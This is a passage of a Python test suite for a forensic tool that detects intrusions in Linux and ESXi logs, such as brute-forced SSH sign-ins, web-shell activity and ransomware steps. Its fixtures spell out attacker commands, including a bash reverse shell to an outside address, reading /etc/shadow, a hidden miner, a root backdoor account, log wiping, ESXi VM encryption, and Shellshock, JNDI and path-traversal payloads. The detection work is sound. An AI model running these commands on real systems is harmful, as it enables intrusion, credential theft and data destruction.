            ("ev-nix-miner", "2026-03-13 23:43:00", "deploy", "nohup /tmp/.x/kworker -o stratum+tcp://203.0.113.9:3333 &", 1), ("ev-nix-history", "2026-03-13 23:43:10", "deploy", "history -c", 1),
            ("ev-nix-guard-off", "2026-03-13 23:42:00", "deploy", "sudo systemctl stop auditd", 3),  # the history, auth.log and the audit log: one finding
            ("ev-nix-root", "2026-03-13 23:42:30", "deploy", "/usr/sbin/useradd -o -u 0 -p (hidden) sysd", 1), ("ev-nix-creds", "2026-03-13 23:41:30", "deploy", "bash -c 'cat /etc/shadow'", 1),
            ("ev-logon-failed", "2026-03-13 23:32:57", "deploy", "", 40), ("ev-account", "2026-03-13 23:42:30", "sysd", "", 1),
            ("ev-nix-typed", "2026-03-14 01:37:40", "root", "echo 'ssh-ed25519 AAAA x' >> /root/.ssh/authorized_keys", 1),
        ], got)
        calm = {(f["rule"], f["event"]["who"]) for f in self.server["findings"] if f["event"] and f["calm"]}
        self.assertEqual({("ev-ssh-noise", "admin"), ("ev-nix-fetch-run", "sam")}, calm)

    def test_a_sign_in_says_how_many_tries_came_first(self):
        detail = next(f["event"]["detail"] for f in self.server["findings"] if f["rule"] == "ev-ssh-guessed")
        self.assertEqual(f"From {OUT}, with a password, after 40 failed tries from there in the day before." + LOCAL, detail)

    def test_a_program_in_a_command_joins_the_file_it_is(self):
        said = next(f for f in self.server["findings"] if f["rule"] == "nix-hidden-tmp" and f["name"] == "kworker")
        self.assertEqual("tmp\\.x", said["folder"])

    def test_an_esxi_host_whose_machines_were_switched_off(self):
        got = self.found(self.host)
        self.assertEqual([
            ("ev-ssh-outside", "root", "", 2), ("ev-nix-tmp-run", "root", "chmod +x /tmp/enc", 1), ("ev-nix-logs", "root", "rm -f /var/log/shell.log", 1), ("ev-esxi-stop", "root", "esxcli vm process kill --type=force --world-id=13", 3),
            ("ev-esxi-encrypt", "root", "/tmp/enc /vmfs/volumes/ds1", 1), ("ev-esxi-snapshots", "root", "vim-cmd vmsvc/snapshot.removeall 4", 1), ("ev-esxi-guard-off", "root", "esxcli system settings kernel set -s execInstalledOnly -v FALSE", 1),
            ("ev-esxi-open", "", "", 1), ("ev-esxi-list", "root", "esxcli vm process list", 1), ("ev-account", "backup", "", 1),
        ], [(rule, who, command, n) for rule, _, who, command, n in got])

    def test_the_toolkit_shows_them_where_windows_ones_are(self):
        tools = {t[0]: t[1] for t in self.server["tools"]}
        self.assertEqual((11, 110, 5), (tools["commands"], tools["signins"], tools["lists"]))
        self.assertEqual(7, len(self.server["opened"]))
        self.assertEqual(["Sign-in log (auth.log)", 4], self.server["opened"]["[root]/var/log/auth.log.2.gz"])
        commands = self.server["commands"]
        # "docker ps" and "apt update" are the two with nothing to say about them.
        self.assertEqual({"Worth reading": 9, "Ordinary": 2}, {o["value"]: o["n"] for f in commands["filters"] if f["id"] == "worth" for o in f["options"]})

    def test_local_times_are_never_called_utc(self):
        self.assertEqual((True, False), (self.server["loose"], self.host["loose"]))
        # Simple and Expert say it beside the time, so each finding from an event says which clock it is on.
        said = {(LOCAL.strip()[:40] in f["event"]["detail"], f["event"].get("loose", False)) for f in self.server["findings"] if f["source"] == "event"}
        self.assertEqual({(True, True), (False, False)}, said)
        rows = list(csv.DictReader(io.StringIO("\n".join(self.server["timeline"]).lstrip("\ufeff"))))
        local = [r["datetime"] for r in rows if LOCAL.strip() in r["message"]]
        self.assertGreater(len(local), 100)
        self.assertEqual([], [t for t in local if t.endswith("Z")])
        self.assertTrue(all(r["datetime"].endswith("Z") for r in rows if LOCAL.strip() not in r["message"]))
        own = "UTC, apart from those that say they are the machine's own local time."
        self.assertEqual((2, 0), (self.server["report"].count(own.replace("'", "&#39;")) + self.server["report"].count(own), self.host["report"].count("apart from those")))
        self.assertIn("Times are UTC, apart from those that say they are the machine's local time.", self.server["ai"]["shown"]["text"])
        self.assertIn("File times are as the listing gives them; times from other records are UTC.</p>", self.host["report"])

    def test_the_report_keeps_what_looks_ordinary_apart(self):
        above, _, rest = self.server["report"].partition("<h2>Looks ordinary</h2>")
        self.assertNotIn("get.docker.com", above.partition("<h2>Typed commands")[0])
        self.assertIn("get.docker.com", rest)
        self.assertIn("tried like this all day", rest)
        self.assertNotIn("dated from 2026-03-09", above)
        rows = list(csv.DictReader(io.StringIO("\n".join(self.server["found"]).lstrip("\ufeff"))))
        self.assertEqual(len([f for f in self.server["findings"] if f["calm"]]), len([r for r in rows if r["Looks ordinary"]]))

    def test_nobody_is_sent_to_windows_records_on_linux(self):
        for got in (self.server, self.host):
            self.assertTrue(got["nix"])
            self.assertEqual({"nixlogs"}, {got["learns"][rule] for rule in ("ev-account", "ev-logon-failed")})
            how = got["report"].partition("<h2>Check it yourself</h2>")[2]
            self.assertIn("bodyfile", how)
            for windows in ("$MFT", "MFTECmd", "Security.evtx", "SAM", "Prefetch"):
                self.assertNotIn(windows, how)

    def test_the_ai_export_hides_the_names(self):
        for got, names in ((self.server, ("deploy", "sysd", "web01", OUT, "198.51.100.23", "10.0.0.4")), (self.host, (OUT,))):
            hidden, shown = got["ai"]["hidden"]["text"], got["ai"]["shown"]["text"]
            for name in names:
                if name != "198.51.100.23":  # its guesses look ordinary, and the export only counts those
                    self.assertIn(name, shown)
                self.assertNotIn(name, hidden)


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class LinuxLogsTogether(unittest.TestCase):
    """Small logs beside each other, in every order: what the worker makes of them."""

    def opened(self, *files, most=0):
        with tempfile.TemporaryDirectory() as folder:
            pairs = []
            for i, (at, lines) in enumerate(files):
                path = Path(folder) / str(i)
                path.write_bytes(lines if isinstance(lines, bytes) else ("\n".join(lines) + "\n").encode())
                pairs.append(f"{path}={at}")
            return node("open", *pairs, most=most)

    def each(self, ask, cases):
        """The answer to each case, four at a time: every one of them starts Node."""
        with ThreadPoolExecutor(4) as pool:
            return list(pool.map(ask, cases))

    @staticmethod
    def record(kind=0, t=0, who="", host="", line="pts/0", ip=""):
        """One record of wtmp or btmp, laid out as utmp(5) has it for a PC. With nothing given it is only zeros."""
        if not kind:
            return bytes(384)
        address = bytes(map(int, ip.split("."))) if ip else b""
        one = struct.pack("<hxxi32s4s32s256shhiii16s20x", kind, 700, line.encode(), b"ts/0", who.encode(), host.encode(), 0, 0, 0, t, 5, address)
        assert len(one) == 384
        return one

    def found(self, got):
        return [(f["rule"], f["event"]["who"], f["event"]["n"]) for f in got["findings"] if f["event"]]

    def ssh(self, t, how="Accepted", ip=OUT, who="sam", zone=0):
        return f"{datetime.fromtimestamp(t + zone, timezone.utc):%b %d %H:%M:%S} web01 sshd[{t % 9999}]: {how} password for {who} from {ip} port 5 ssh2"

    def audit(self, t, number, ip=OUT):
        return f"type=USER_LOGIN msg=audit({t}.201:{number}): pid=1 uid=0 auid=1000 ses=1 msg='op=login acct=\"sam\" exe=\"/usr/sbin/sshd\" hostname={ip} addr={ip} terminal=ssh res=success'"

    @staticmethod
    def ran(t, number, run, who="www-data", uid=33, auid=4294967295):
        """One command as the audit log writes it, with the account's name where the log has names."""
        words = " ".join(f'a{i}="{w}"' if " " not in w else f"a{i}={w.encode().hex().upper()}" for i, w in enumerate(run))
        names = f'\x1dAUID="unset" UID="{who}"' if who else ""
        head = f"msg=audit({t}.201:{number}):"
        return [f'type=SYSCALL {head} arch=c000003e syscall=59 success=yes exit=0 ppid=9 pid=10 auid={auid} uid={uid} gid={uid} euid={uid} comm="x" exe="/usr/bin/{run[0].split("/")[-1]}" key=(null){names}',
                f"type=EXECVE {head} argc={len(run)} {words}"]

    def served(self, *runs, **more):
        lines = [line for i, run in enumerate(runs) for line in self.ran(T + i * 60, i + 1, run, **more)]
        got = self.opened(("x/var/log/audit/audit.log", lines))
        return [[n.split("  ", 2)[2] for n in f["names"]] or [f["event"]["command"]] for f in got["findings"] if f["rule"] == "ev-served-linux"]

    def test_a_web_servers_account_that_types_commands(self):
        look = [["id"], ["cat", "/etc/passwd"], ["curl", "-s", "-o", "/var/tmp/a", "http://203.0.113.66/a"]]
        self.assertEqual([["curl -s -o /var/tmp/a http://203.0.113.66/a", "cat /etc/passwd", "id"]], self.served(*look))
        self.assertEqual(1, len(self.served(*look, who="")))  # a log that has only numbers
        self.assertEqual(1, len(self.served(["cat", "/srv/www/wp-config.php"], ["whoami"])))
        self.assertEqual([["bash -i >& /dev/tcp/203.0.113.66/443 0>&1"]], [[w.replace("bash -c ", "").strip("'\"") for w in one] for one in self.served(["bash", "-c", "bash -i >& /dev/tcp/203.0.113.66/443 0>&1"])])  # one is enough

    def test_what_a_web_servers_account_does_every_day(self):
        self.assertEqual([], self.served(["sh", "-c", "/usr/sbin/sendmail -t -i"], ["/usr/bin/wkhtmltopdf", "/srv/a.html", "/srv/a.pdf"], ["convert", "a.png", "-resize", "50%", "b.png"], ["uname"], ["id", "-u"],
                                         ["php", "/srv/www/cron.php"], ["curl", "-s", "https://shop.example.test/cron"], ["wget", "-q", "-O", "-", "https://shop.example.test/wp-cron.php"], ["curl", "-o", "/tmp/up", "http://10.0.0.8/up"]))
        self.assertEqual([], self.served(["whoami"], ["sh", "-c", "whoami"], ["/usr/bin/whoami"]))  # the same one again is still one
        self.assertEqual([], self.served(["id"], ["cat", "/etc/passwd"], who="sam", uid=1000, auid=1000))  # a person's account

    def test_a_sign_in_taken_out_of_one_log_still_counts(self):
        both = [("x/var/log/auth.log", [self.ssh(T + 7300)]), ("x/var/log/audit/audit.log", [self.audit(T, 1), self.audit(T + 7300, 2)])]
        self.assertEqual([("ev-ssh-outside", "sam", 2)], self.found(self.opened(*both)))
        # In local time, auth.log is hours away from the audit log. They are still the same two.
        both = [("x/var/log/auth.log", [self.ssh(T, zone=7200), self.ssh(T + 100, zone=7200)]), ("x/var/log/audit/audit.log", [self.audit(T, 1), self.audit(T + 100, 2)])]
        self.assertEqual([("ev-ssh-outside", "sam", 2)], self.found(self.opened(*both)))

    def test_who_signed_in_when_auth_log_was_emptied(self):
        boot = self.record(2, T - 9000, "reboot", "6.1.0-18-amd64", "~")
        wtmp = boot + self.record(7, T, "sam", "gate.example.test", ip=OUT) + self.record(8, T + 50) + self.record(7, T + 90, "ada", "10.0.0.9", ip="10.0.0.9")
        btmp = b"".join(self.record(6, T - 600 + i, "sam", OUT, "ssh:notty", OUT) for i in range(30))
        got = self.opened(("x/var/log/wtmp", wtmp), ("x/var/log/btmp", btmp), ("x/var/log/auth.log", [f"{datetime.fromtimestamp(T + 9999, timezone.utc):%b %d %H:%M:%S} web01 systemd[1]: Started."]))
        self.assertEqual({("ev-ssh-guessed", "sam", 1), ("ev-ssh-in", "ada", 1), ("ev-logon-failed", "sam", 30)}, set(self.found(got)))
        self.assertEqual(["Sign-in records", 4], got["opened"]["x/var/log/wtmp"])
        self.assertFalse(got["loose"], "its times are UTC")

    def test_one_sign_in_in_three_logs_is_one(self):
        wtmp = self.record(7, T, "sam", OUT, ip=OUT) + self.record(8, T + 50) + self.record(7, T + 7300, "sam", OUT, ip=OUT)
        files = [("x/var/log/wtmp", wtmp), ("x/var/log/audit/audit.log", [self.audit(T, 1), self.audit(T + 7300, 2)]), ("x/var/log/auth.log", [self.ssh(T, zone=3600), self.ssh(T + 7300, zone=3600)])]
        for some in (files, files[::-1], files[:2], files[:1], files[::2]):
            self.assertEqual([("ev-ssh-outside", "sam", 2)], self.found(self.opened(*some)), [at for at, _ in some])

    def test_a_running_program_in_a_whole_collection(self):
        exe = ("uac/live_response/process/running_processes_full_paths.txt", ["lrwxrwxrwx 1 www-data www-data 0 Mar 13 23:50 /proc/800/exe -> /tmp/.x/helper (deleted)", "lrwxrwxrwx 1 root root 0 Mar 13 23:50 /proc/1/exe -> /usr/lib/systemd/systemd"])
        ps = ("uac/live_response/process/ps_-eo_user_pid_ppid_pcpu_pmem_tty_stat_lstart_args.txt", ["www-data     800       1  0.0  0.1 ?        S    Fri Mar 13 23:41:00 2026 /tmp/.x/helper -d"])
        got = self.opened(exe, ps)
        live = [f for f in got["findings"] if f["rule"] == "ev-nix-live"]
        self.assertEqual(["www-data"], sorted({f["event"]["who"] for f in live}))
        self.assertEqual({"ev-nix-live"}, {f["rule"] for f in got["findings"]}, "what ran is not something typed into a shell")
        self.assertTrue(got["nix"])
        self.assertEqual(["Running programs (/proc)", 2], got["opened"][exe[0]])

    @staticmethod
    def asked(ip, page, *, sent=45, status=200, how="GET", at=0, agent="Mozilla/5.0"):
        return f'{ip} - - [{datetime.fromtimestamp(T + at, timezone.utc):%d/%b/%Y:%H:%M:%S} +0000] "{how} {page} HTTP/1.1" {status} {sent or "-"} "-" "{agent}"'

    def web(self, *lines, name="access.log"):
        got = self.opened(("x/var/log/apache2/" + name, list(lines)))
        return {f["rule"]: f for f in got["findings"] if f["rule"].startswith("ev-web")}

    def test_an_attack_that_only_got_the_home_page_is_weak(self):
        visits = [self.asked(f"192.0.2.{10 + i % 4}", "/", at=i) for i in range(6)]
        still = self.asked("192.0.2.10", "/", sent=0, status=304, at=9)
        php, shock = "/?s=/Index/\\\\think\\\\app/invokefunction&function=x", {"agent": "() { " + ":;}; echo x"}
        home = lambda at=60, **more: self.asked(OUT, php, at=at, **more)
        cases = {
            "the home page": ([*visits, home()], "ev-web-home"),
            "posted to it": ([*visits, home(how="POST")], "ev-web-home"),
            "visits that came later": ([home(at=0), *(self.asked(f"192.0.2.{10 + i % 4}", "/", at=60 + i) for i in range(6))], "ev-web-home"),
            "Shellshock on a page that is a file": ([*visits, still, self.asked(OUT, "/", at=60, **shock)], "ev-web-home"),
            # Everything that is not certain stays as it was.
            "another answer": ([*visits, home(sent=812)], "ev-web-attack"),
            "one of two is another": ([*visits, home(), home(at=61, sent=812)], "ev-web-attack"),
            "too few visits": ([*visits[:4], home()], "ev-web-attack"),
            "all from two addresses": ([*(self.asked(f"192.0.2.{10 + i % 2}", "/", at=i) for i in range(9)), home()], "ev-web-attack"),
            "Shellshock on what may be a program": ([*visits, self.asked(OUT, "/", at=60, **shock)], "ev-web-attack"),
            "another page": ([*visits, self.asked(OUT, "/shop" + php[1:], at=60)], "ev-web-attack"),
            "an attack that shows nothing when it works": ([*visits, still, self.asked(OUT, "/", at=60, agent="$" + "{jndi:ldap://a.example/x}")], "ev-web-attack"),
        }
        got = dict(zip(cases, self.each(lambda case: self.web(*case[0]), cases.values())))
        for name, (_, rule) in cases.items():
            with self.subTest(name):
                self.assertEqual({rule}, {r for r in got[name] if r in ("ev-web-home", "ev-web-attack")})
        self.assertEqual(got["the home page"]["ev-web-home"]["key"], got["another answer"]["ev-web-attack"]["key"], "a mark somebody gave it still fits")
        self.assertIn("just as large as for everybody else (45 bytes)", got["the home page"]["ev-web-home"]["event"]["detail"])

    def test_the_servers_own_shell(self):
        shell, visits = "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", [self.asked(f"192.0.2.{10 + i % 4}", "/", at=i) for i in range(6)]
        ran = lambda ip, sent, at=60, page=shell, **more: self.asked(ip, page, sent=sent, at=at, how="POST", **more)
        cases = {
            "two addresses": [*visits, ran(OUT, 14), ran("198.51.100.23", 338, 90)],
            "one": [ran(OUT, 14)],
            "written twice over": [ran(OUT, 14, page="/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/bash")],
            "refused": [ran(OUT, 199, status=403), ran(OUT, 199, status=404)],
            "everybody gets the home page": [*visits, ran(OUT, 45)],
            "a page that is called that": [ran(OUT, 14, page="/docs/bin/sh")],
            "another file": [ran(OUT, 1746, page="/cgi-bin/.%2e/.%2e/.%2e/etc/passwd")],
        }
        got = dict(zip(cases, self.each(lambda lines: self.web(*lines), cases.values())))
        self.assertEqual({"two addresses", "one", "written twice over"}, {name for name, found in got.items() if "ev-web-ran" in found})
        both, one = got["two addresses"], got["one"]["ev-web-ran"]["event"]
        self.assertIn("2 requests from 2 addresses answered OK (2xx), with answers of 2 different sizes", both["ev-web-ran"]["event"]["detail"])
        self.assertEqual({"kind": ["Attack"]}, both["ev-web-ran"]["event"]["open"]["filters"])
        self.assertEqual({"kind": ["Attack"], "host": [OUT]}, one["open"]["filters"])
        self.assertIn("ev-web-tried", both, "what each address did is still told, under the number it had")

    def test_what_a_web_request_started(self):
        at, secret = "uac/live_response/process/", "DB_PASSWORD=" + "hunter2-not-shown"
        cgi = lambda script, uri, ip=OUT, more=(): ["PATH=/usr/bin", secret, "GATEWAY_INTERFACE=CGI/1.1", f"REMOTE_ADDR={ip}", "REQUEST_METHOD=POST", f"REQUEST_URI={uri}", f"SCRIPT_FILENAME={script}", *more]
        climbed = "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh"
        files = [
            (at + "proc/1/environ.txt", ["PATH=/usr/bin", secret]),
            (at + "proc/800/environ.txt", cgi("/bin/sh", climbed, more=["PWD=/var/tmp/.x"])), (at + "proc/800/cmdline.txt", ["sh", ".src.sh"]), (at + "proc/800/comm.txt", ["sh"]),
            (at + "proc/801/environ.txt", cgi("/bin/sh", climbed)), (at + "proc/801/comm.txt", ["helper"]),
            (at + "proc/802/environ.txt", cgi("/usr/lib/cgi-bin/report.cgi", "/cgi-bin/report.cgi?key=" + secret, "192.0.2.10")), (at + "proc/802/comm.txt", ["report.cgi"]),
        ]
        old = (at + "ps_-eo_pid_user_lstart_args.txt", ["  PID USER                      STARTED COMMAND", "    1 root     Sat Mar  7 10:00:00 2026 /sbin/init", "  800 daemon   Fri Mar 13 23:41:00 2026 sh .src.sh", "  801 daemon   Fri Mar 13 23:41:30 2026 helper -d"])
        dated, bare = self.each(lambda more: self.opened(*files, *more), [[old, ("uac/[root]/etc/timezone", ["Etc/UTC"])], []])
        for got in (dated, bare):
            mine = [f for f in got["findings"] if f["rule"] == "ev-nix-web-run"]
            self.assertEqual([2], [f["event"]["n"] for f in mine], "one finding for one address, and none for the site's own program")
            self.assertNotIn("ev-nix-typed", {f["rule"] for f in got["findings"]}, "nobody typed these")
            self.assertIn("The request asked for a shell and not for a page: POST /cgi-bin/../../bin/sh from " + OUT, mine[0]["event"]["detail"])
            self.assertEqual("What web requests started (/proc)", next(f["what"] for f in got["evidence"]["more"]["files"] if f["name"] == "environ.txt"))
            self.assertEqual(1, sum(f["name"] == "environ.txt" for f in got["evidence"]["more"]["files"]), "read together, and one row")
            self.assertEqual(*(got["evidence"]["kinds"]["linux"][k] for k in ("files", "read")), "and every one of them counts as read")
            self.assertEqual([3], [len(x["rows"]) for x in got["evidence"]["more"]["lists"] if x["title"].startswith("Started by a web request")])
            self.assertNotIn("hunter2", json.dumps(got))
            self.assertNotIn(OUT, got["ai"]["hidden"]["text"])
            self.assertTrue(all(total == 0 for name, (_, total) in got["opened"].items() if name.endswith("environ.txt")), "nobody can open one")
        event = next(f for f in dated["findings"] if f["rule"] == "ev-nix-web-run")
        self.assertEqual(("2026-03-13 23:41:30", "helper -d"), (event["when"], event["event"]["command"]), "when it was started, and the program before the shells")
        self.assertIn("In all 2 programs: 800 sh .src.sh; 801 helper -d", event["event"]["detail"])
        self.assertIn("The time is when it was collected", next(f for f in bare["findings"] if f["rule"] == "ev-nix-web-run")["event"]["detail"])

    def test_the_older_list_of_running_programs(self):
        at, line = "uac/live_response/process/", lambda pid, what, who="root": f"{pid:5} {who:8} Fri Mar 13 23:41:00 2026 {what}"
        old = (at + "ps_-eo_pid_user_lstart_args.txt", ["  PID USER                      STARTED COMMAND", line(2, "[kthreadd]"), line(15, "[kworker/0:1]"), line(50, "/bin/sh /tmp/uac/uac -p full"), line(53, "ps -eo pid,user,lstart,args"),
                                                         line(60, "sh .src.sh", "daemon"), line(61, "/tmp/helper -d", "daemon"), line(62, "[kworker/0:9]", "daemon"), line(63, "sh ./build.sh", "sam"), line(64, "bash ../run.sh", "sam")])
        full = lambda pid, parent, what, who="root": f"{who:8} {pid:7} {parent:7}  0 Mar13 ?        00:00:00 {what}"
        parents = (at + "ps_-ef.txt", ["UID          PID    PPID  C STIME TTY          TIME CMD", full(2, 0, "[kthreadd]"), full(15, 2, "[kworker/0:1]"), full(50, 9, "/bin/sh /tmp/uac/uac -p full"), full(52, 50, "ps -ef"),
                                       full(60, 1, "sh .src.sh", "daemon"), full(61, 1, "/tmp/helper -d", "daemon"), full(62, 1, "[kworker/0:9]", "daemon"), full(63, 1, "sh ./build.sh", "sam"), full(64, 1, "bash ../run.sh", "sam")])
        zone = ("uac/[root]/etc/timezone", ["Etc/UTC"])
        told = lambda *files: {f["event"]["command"]: f["event"]["detail"] for f in self.opened(*files, zone)["findings"] if f["rule"] == "ev-nix-live"}
        both, alone = self.each(lambda files: told(*files), [(old, parents), (old,)])
        self.assertEqual({"sh .src.sh", "/tmp/helper -d", "[kworker/0:9]"}, set(both))
        self.assertIn("Runs a script with a hidden name", both["sh .src.sh"])
        self.assertIn("started by 1", both["/tmp/helper -d"])
        self.assertNotIn("/bin/sh /tmp/uac/uac -p full", both, "UAC itself")
        self.assertEqual({}, {c: d for c, d in alone.items() if "/tmp/" in c or "kworker" in c}, "with no parents nobody can tell UAC from the rest")

    def test_esxi_writes_sign_ins_to_syslog(self):
        esxi = lambda t, what: f"{datetime.fromtimestamp(t, timezone.utc):%Y-%m-%dT%H:%M:%S}.058Z {what}"
        lines = [esxi(T, "In(14) Jumper2[131343]: Log for VMware ESXi version=8.0.3"), esxi(T + 5, f"In(38) sshd-session[900]: Accepted keyboard-interactive/pam for root from {OUT} port 5 ssh2")]
        old = [esxi(T, "sshd[2100]: Connection from " + OUT), esxi(T + 5, f"sshd[2100]: Accepted password for root from {OUT} port 5 ssh2")]
        linux = [f"{stamp} web01 systemd[1]: Started x." for stamp in ("Mar 13 23:41:00", "2026-03-13T23:41:00.123456+00:00")] + [self.ssh(T)]
        # A Linux log of the same name is read too, as what it is.
        for name, text, esx in (("var/run/log/syslog.log", lines, True), ("syslog.5.gz", gzip.compress("\n".join(lines).encode()), True), ("var/log/syslog.log", old, True),
                                   ("var/log/syslog", linux, False), ("syslog.5.gz", gzip.compress("\n".join(linux).encode()), False)):
            with self.subTest(name, esxi=esx):
                got = self.opened((name, text), ("var/run/log/shell.log", [esxi(T, "In(14) shell[1]: [root]: ls")]))
                self.assertEqual([("ev-ssh-outside", "root" if esx else "sam", 1)], [f for f in self.found(got) if f[0].startswith("ev-ssh")])
                self.assertIn("ESXi system log (syslog)" if esx else "System log", {f["what"] for f in got["evidence"]["more"]["files"]})

    def test_a_packed_file_that_is_no_file_list_stops_nothing(self):
        shell = ("var/run/log/shell.log", ["2026-03-13T23:41:00Z shell[1]: [root]: esxcli system settings advanced set -o /User/ExecInstalledOnly -i 0"])
        got = self.opened(("var/run/log/vmkwarning.3.gz", gzip.compress(b"2026-03-13T23:41:00Z cpu1: nothing a list would have\n")), shell)
        self.assertIn("ev-esxi-guard-off", {f["rule"] for f in got["findings"]})
        self.assertEqual([("var/run/log/vmkwarning.3.gz", "Not read: Trawl does not know this kind of file.")], [(f["path"], f["why"]) for f in got["evidence"]["failed"]])
        # The list of a drive's files that lies beside the evidence is still the file list.
        listed = self.opened(("files.csv", ["Folder,Name,Size,Modified,Created", "tmp,kinsing_aB3dE5fG,5000,2026-03-13 10:00:00,2026-03-13 09:00:00"]), shell)
        self.assertEqual({"nix-miner-copies", "ev-esxi-guard-off"}, {f["rule"] for f in listed["findings"]})
        self.assertEqual([], listed["evidence"]["failed"])

    def test_the_journal_beside_other_logs(self):
        with tempfile.TemporaryDirectory() as folder:
            node("journal", folder)
            auth, old, journal = ((Path(folder) / name).read_bytes() for name in ("auth", "old", "journal"))
        at = "x/var/log/journal/0123456789abcdef0123456789abcdef/system.journal"
        alone = self.found(self.opened((at, journal)))
        self.assertEqual({("ev-ssh-guessed", "sam", 1), ("ev-logon-failed", "root", 30)}, {f for f in alone if f[0] in ("ev-ssh-guessed", "ev-logon-failed")})
        self.assertIn("ev-nix-guard-off", {f[0] for f in alone})
        wtmp = ("x/var/log/wtmp", self.record(7, T + 61, "sam", OUT, ip=OUT))
        self.assertEqual(alone, self.found(self.opened((at, journal), ("x/var/log/auth.log", auth), wtmp)), "nothing counts twice")
        local = self.found(self.opened((at, journal), ("x/var/log/auth.log", old)))
        self.assertEqual([("ev-ssh-guessed", "sam", 1)], [f for f in local if f[0].startswith("ev-ssh")], "nor when auth.log is in local time")

    def test_two_accounts_from_one_address(self):
        """Two that signed in within seconds are two, whichever log has them."""
        wtmp = self.record(7, T + 2, "ada", OUT, ip=OUT) + self.record(7, T + 3, "sam", OUT, ip=OUT)
        got = self.found(self.opened(("x/var/log/wtmp", wtmp), ("x/var/log/audit/audit.log", [self.audit(T + 2, 1)])))
        self.assertEqual([("ev-ssh-outside", "ada", 1), ("ev-ssh-outside", "sam", 1)], sorted(got))

    def test_sign_ins_that_were_blanked_out(self):
        one = lambda t: self.record(7, t, "ada", "10.0.0.9", ip="10.0.0.9")
        said = lambda *parts: [(f["when"], f["event"]["n"]) for f in self.opened(("x/var/log/wtmp", b"".join(parts)))["findings"] if f["rule"] == "ev-nix-blanked"]
        self.assertEqual([("2026-03-13 23:41:00", 1)], said(one(T), self.record(), one(T + 600)))
        self.assertEqual([], said(one(T), one(T + 600)))
        self.assertEqual([], said(one(T), one(T + 600), self.record(), self.record()), "zeros at the end are what a crash leaves")
        self.assertEqual([], said(one(T), self.record() * 200, one(T + 600)))

    def test_the_order_of_the_files_changes_nothing(self):
        logs = [("x/var/log/auth.log", ["# a line that is no record", self.ssh(T, "Failed"), self.ssh(T + 9)]), ("copy/var/log/auth.log", [self.ssh(T, "Failed"), self.ssh(T + 9)])]
        one, two = ([(f["key"], f["event"]) for f in self.opened(*files)["findings"] if f["event"]] for files in (logs, logs[::-1]))
        self.assertEqual(one, two)
        self.assertEqual(1, one[0][1]["n"])

    def test_one_command_in_three_records_is_one_finding(self):
        got = self.opened(("x/root/.bash_history", [f"#{T}", 'bash -c "cat /etc/shadow"']), ("x/var/log/auth.log", [f"{self.ssh(T)[:15]} web01 sudo: sam : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/bash -c cat /etc/shadow"]),
                          ("x/var/log/audit/audit.log", [f'type=EXECVE msg=audit({T}.201:1): argc=3 a0="bash" a1="-c" a2={"cat /etc/shadow".encode().hex().upper()}']))
        self.assertEqual([("ev-nix-creds", 3)], [(rule, n) for rule, _, n in self.found(got)])

    def test_an_address_in_a_refused_command_is_not_where_it_came_from(self):
        got = self.opened(("x/var/log/auth.log", [f"{self.ssh(T)[:15]} web01 sudo: sam : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/curl http://198.51.100.7/a"]))
        self.assertEqual([], self.found(got))

    def test_failed_sign_ins_make_room_for_the_rest(self):
        got = self.opened(("x/var/log/auth.log", [self.ssh(T, ip="203.0.113.77"), *[self.ssh(T + 1 + i, "Failed") for i in range(60)]]), most=50)
        self.assertEqual((11, 50), (got["evidence"]["more"]["dropped"], got["evidence"]["more"]["events"]))
        self.assertEqual([("ev-ssh-outside", "sam", 1), ("ev-ssh-noise", "sam", 49)], self.found(got))

    def test_a_sign_in_over_tailscale_is_not_from_the_internet(self):
        mesh = "100.101.102.103"
        got = self.opened(("x/var/log/auth.log", [self.ssh(T, ip=mesh), self.ssh(T + 60, ip="10.0.0.9"), self.ssh(T + 120)]))
        self.assertEqual({("ev-mesh-in", "sam", 1), ("ev-ssh-in", "sam", 1), ("ev-ssh-outside", "sam", 1)}, set(self.found(got)))
        # Guessing from there and getting in is what it is from anywhere.
        got = self.opened(("x/var/log/auth.log", [*[self.ssh(T + i, "Failed", ip=mesh) for i in range(12)], self.ssh(T + 60, ip=mesh)]))
        self.assertIn("ev-ssh-guessed", {f[0] for f in self.found(got)})
        self.assertNotIn("ev-mesh-in", {f[0] for f in self.found(got)})

    def test_a_long_history_is_one_finding(self):
        """Its newest commands and the older ones worth a look are two lists. They had one key and were two findings."""
        plain, mark = [f"ls /srv/{i}" for i in range(250)], "useradd backup2"
        told = lambda lines: [(f["rule"], f["event"]["what"], f["event"]["command"]) for f in self.opened(("x/root/.bash_history", lines))["findings"] if f["event"]]
        self.assertEqual([("ev-nix-typed", "1 of the newest 200 commands is marked, and 2 older", "useradd third\nuseradd second\nuseradd first")], told(["useradd first", "useradd second", *plain, "useradd third"]))
        self.assertEqual([("ev-nix-typed", "1 older command is marked, and none of the newest", mark)], told([mark, *plain]))
        self.assertEqual([("ev-nix-typed", "1 of 11 commands is marked", mark)], told([*plain[:10], mark]))

    # ---- the machine's time zone

    @staticmethod
    def zone_file(steps=(), rule="CET-1CEST,M3.5.0,M10.5.0/3"):
        """A made-up zone file (RFC 9636): one hour ahead in winter, two in summer. ``steps``: (when, summer or not)."""
        def block(wide, steps):
            head = b"TZif2" + bytes(15) + struct.pack(">6I", 0, 0, 0, len(steps), 2, 9)
            return head + b"".join(struct.pack(">q" if wide else ">i", t) for t, _ in steps) + bytes(int(s) for _, s in steps) + struct.pack(">iBBiBB", 3600, 0, 0, 7200, 1, 4) + b"CET\0CEST\0"
        return block(False, ()) + block(True, steps) + f"\n{rule}\n".encode()

    def zoned(self, *clock, t=T, ahead=3600):
        """One sign-in from the internet, in a log in local time, beside files that say the time zone."""
        got = self.opened(("x/var/log/auth.log", [self.ssh(t, zone=ahead)]), *clock)
        one = next(f for f in got["findings"] if f["event"])
        return got, one

    def test_local_times_become_utc_with_the_machines_time_zone(self):
        bare, before = self.zoned()
        self.assertTrue(bare["loose"])
        self.assertIn(LOCAL.strip(), before["event"]["detail"])
        summer = T + 120 * 86400
        clocks = (("x/etc/timezone", ["Europe/Brussels"]), ("x/etc/localtime", b"/usr/share/zoneinfo/Europe/Brussels"), ("x/etc/localtime", self.zone_file()), ("x/etc/sysconfig/clock", ['ZONE="Europe/Brussels"', "UTC=true"]),
